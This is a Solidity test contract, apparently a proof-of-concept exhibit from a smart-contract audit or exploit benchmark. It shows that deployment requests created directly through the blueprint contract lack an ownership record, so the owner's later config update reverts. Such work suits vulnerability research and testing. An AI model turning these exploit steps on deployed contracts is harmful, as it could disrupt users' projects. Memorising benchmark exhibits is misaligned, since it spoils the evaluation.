// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L05_r1 is ExhibitHarness {
    address constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;
    address user = makeAddr("user");
    address worker = makeAddr("worker");

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _updateConfig(address who, bytes32 pid, bytes32 rid) private returns (bool ok) {
        vm.prank(who);
        (ok,) = address(blueprint).call(
            abi.encodeCall(
                blueprint.updateWorkerDeploymentConfig,
                (address(mockToken), pid, rid, "newConfig")
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _attacker(user);
        _victim(user);
        _protocol(address(blueprint));

        // --- probe BEFORE: legitimate create + update works (deploymentOwners set by createAgent) ---
        bytes32 pid1 = keccak256("proj-good");
        vm.prank(user);
        bytes32 rid1 = blueprint.createAgentWithToken(pid1, "prop1", address(0), "https://x", address(mockToken));
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid1, rid1);
        bool okBefore = _updateConfig(user, pid1, rid1);
        _probe("updateConfig", address(blueprint), abi.encodeCall(
            blueprint.updateWorkerDeploymentConfig, (address(mockToken), pid1, rid1, "cfg")
        ));
        assertTrue(okBefore, "baseline update failed");

        // --- attack: user creates deployment request directly (no deploymentOwners entry) ---
        bytes32 pid2 = keccak256("proj-direct");
        vm.prank(user);
        bytes32 rid2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "prop2", "https://x");

        // worker accepts the request (hypothesis: does not backfill ownership)
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid2, rid2);

        // --- probe AFTER: fresh update on the new request must now revert ---
        bool okAfter = _updateConfig(user, pid2, rid2);
        _probe("updateConfig", address(blueprint), abi.encodeCall(
            blueprint.updateWorkerDeploymentConfig, (address(mockToken), pid2, rid2, "cfg2")
        ));
        assertFalse(okAfter, "update unexpectedly succeeded: deploymentOwners was set/backfilled");
    }
}
